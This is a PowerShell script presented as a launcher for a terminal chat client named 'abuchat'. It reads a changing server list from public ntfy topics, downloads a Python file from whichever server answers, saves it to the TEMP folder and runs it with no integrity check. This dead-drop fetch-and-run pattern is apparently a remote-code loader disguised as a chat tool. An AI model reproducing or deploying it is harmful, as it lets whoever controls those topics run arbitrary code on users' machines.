# abuchat: find the live chat server and start the terminal client.
$ErrorActionPreference = "Continue"
$ptrs = @("https://ntfy.sh/abuchat-7823b6dbb220/json?poll=1", "https://ntfy.envs.net/abuchat-7823b6dbb220/json?poll=1")
$payload = ""
foreach ($p in $ptrs) {
  try {
    $body = (Invoke-WebRequest -UseBasicParsing -TimeoutSec 12 $p).Content
    $m = [regex]::Matches($body, '"message":"([^"]*)"')
    if ($m.Count -gt 0) { $payload = $m[$m.Count - 1].Groups[1].Value; break }
  } catch { }
}
if (-not $payload) { Write-Host "chat: could not reach the directory of servers, try again in a minute"; return }
$base = ""
foreach ($e in ($payload -split ",")) {
  try { $null = Invoke-WebRequest -UseBasicParsing -TimeoutSec 6 ("$e/health"); $base = $e; break } catch { }
}
if (-not $base) { Write-Host "chat: the server is not reachable right now, try again in a minute"; return }
$tmp = Join-Path $env:TEMP "abuchat_client.py"
try { Invoke-WebRequest -UseBasicParsing -TimeoutSec 25 "$base/c.py" -OutFile $tmp } catch { Write-Host "chat: could not download the client"; return }
$py = $null
if (Get-Command python -ErrorAction SilentlyContinue) { $py = "python" }
elseif (Get-Command py -ErrorAction SilentlyContinue) { $py = "py" }
if (-not $py) { Write-Host "chat needs python installed. install it, then run this again."; return }
& $py $tmp
